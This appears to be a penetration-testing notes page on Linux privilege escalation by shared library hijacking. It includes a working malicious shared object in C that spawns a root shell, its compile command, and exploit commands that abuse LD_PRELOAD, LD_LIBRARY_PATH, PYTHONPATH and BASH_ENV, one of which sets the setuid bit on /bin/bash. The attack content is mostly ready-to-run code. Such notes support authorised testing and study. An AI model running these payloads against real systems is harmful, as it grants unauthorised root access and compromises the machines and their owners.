---
title: "Shared Library Hijacking | Linux Privilege Escalation"
description: >-
  Shared library hijacking notes for abusing missing or writable shared objects loaded by privileged Linux binaries.
icon: link
layout:
  title:
    visible: true
---

# Shared Library Hijacking

Shared library hijacking abuses the dynamic loader when a privileged binary loads a missing, writable, or attacker-controlled shared object. A malicious `.so` can execute code with the privileges of the loading process.

## Methodology

* Use `ldd`, `strace`, or error output to find missing or writable libraries.
* Confirm the library search path and whether the privileged binary loads the controlled object.
* Compile a minimal shared object payload and trigger the privileged binary.

## Quick Checks

```bash
ldd <binary>
strace -f <binary> 2>&1 | grep -i open
```

## LD_PRELOAD And LD_LIBRARY_PATH

When a sudo rule preserves loader variables or a privileged execution path allows controlled library search paths, a malicious shared object can execute as the privileged user.

Create a minimal shared library:

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
    exit(0);
}
```

Compile it:

```bash
gcc -fPIC -shared -o /tmp/evil.so /tmp/evil.c -nostartfiles
```

Use it only when the target execution context actually preserves or honors the loader variable:

```bash
sudo LD_PRELOAD=/tmp/evil.so program
LD_LIBRARY_PATH=/tmp program
```

### Sudo Environment Variables

Check whether sudo preserves dangerous variables:

```bash
sudo -l
```

Interesting `env_keep` values include:

| Variable | Abuse Idea |
| --- | --- |
| `LD_PRELOAD` | Load a malicious shared object before normal libraries. |
| `LD_LIBRARY_PATH` | Redirect library lookup to attacker-controlled paths. |
| `PATH` | Force relative command execution through attacker-controlled binaries. |
| `PYTHONPATH` | Load malicious Python modules in sudo-run Python code. |
| `PERL5LIB` | Load malicious Perl modules in sudo-run Perl code. |

### PYTHONPATH Example

If a sudo rule runs Python and preserves `PYTHONPATH`:

```bash
echo 'import os; os.system("/bin/bash")' > /tmp/evil.py
export PYTHONPATH=/tmp
sudo python -c "import evil"
```

### BASH_ENV Example

If a privileged program runs `sh` in a way that sources `BASH_ENV`, test with a controlled script:

```bash
cat > /tmp/script.sh <<'EOF'
chmod +s /bin/bash
EOF
chmod +x /tmp/script.sh
export BASH_ENV=/tmp/script.sh
/path/to/suid_binary
```

<table data-view="cards" data-full-width="false" data-search="false"><thead><tr><th></th><th></th><th></th><th data-hidden data-card-target data-type="content-ref"></th></tr></thead><tbody><tr><td><h3><i class="fa-link" style="color:$primary;">:link:</i></h3></td><td><h4>libwelcome.so Hijacking</h4></td><td>Shared Library Hijacking (libwelcome.so) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="libwelcome-shared-library-hijacking-linux-privilege-escalation.md">libwelcome-shared-library-hijacking-linux-privilege-escalation.md</a></td></tr></tbody></table>
